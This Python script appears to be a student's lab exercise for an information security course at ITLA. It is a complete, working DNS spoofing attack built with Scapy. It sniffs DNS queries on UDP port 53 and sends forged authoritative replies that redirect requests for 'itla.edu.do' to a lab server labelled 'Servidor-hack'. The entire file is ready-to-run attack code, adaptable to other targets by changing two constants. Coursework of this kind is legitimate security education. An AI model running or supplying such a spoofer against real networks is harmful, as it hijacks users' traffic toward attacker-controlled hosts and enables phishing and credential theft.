#!/usr/bin/env python3
"""
DNS Spoofing / DNS Poisoning Attack
Práctica Seguridad de la Información - ITLA
Matrícula: 20250730

Requisitos: pip install scapy
Uso: sudo python3 dns_spoofing.py
"""

from scapy.all import *
import threading

TARGET_DOMAIN = 'itla.edu.do.'
FAKE_IP       = '10.25.7.97'   # IP del Servidor-hack (VLAN 30)
IFACE         = 'eth0'         # Cambiar según interfaz del atacante

def dns_spoof(pkt):
    if not (pkt.haslayer(DNSQR) and pkt[DNS].qr == 0):
        return
    qname = pkt[DNSQR].qname.decode()
    if TARGET_DOMAIN not in qname:
        return

    print(f'[*] Interceptando consulta DNS para {qname}')
    ip  = pkt[IP]
    udp = pkt[UDP]

    spoofed = (
        IP(dst=ip.src, src=ip.dst) /
        UDP(dport=udp.sport, sport=udp.dport) /
        DNS(
            id=pkt[DNS].id,
            qr=1, aa=1, rd=0, ra=1,
            qd=pkt[DNS].qd,
            an=DNSRR(rrname=pkt[DNSQR].qname,
                     ttl=300,
                     rdata=FAKE_IP)
        )
    )
    send(spoofed, verbose=0)
    print(f'[+] Respuesta falsa enviada: {qname} -> {FAKE_IP}')

print('[*] Iniciando DNS Spoofing...')
print(f'[*] Dominio objetivo : {TARGET_DOMAIN}')
print(f'[*] Redirigiendo a   : {FAKE_IP}')
print('[*] Presiona Ctrl+C para detener')
sniff(filter='udp port 53', prn=dns_spoof, iface=IFACE, store=0)
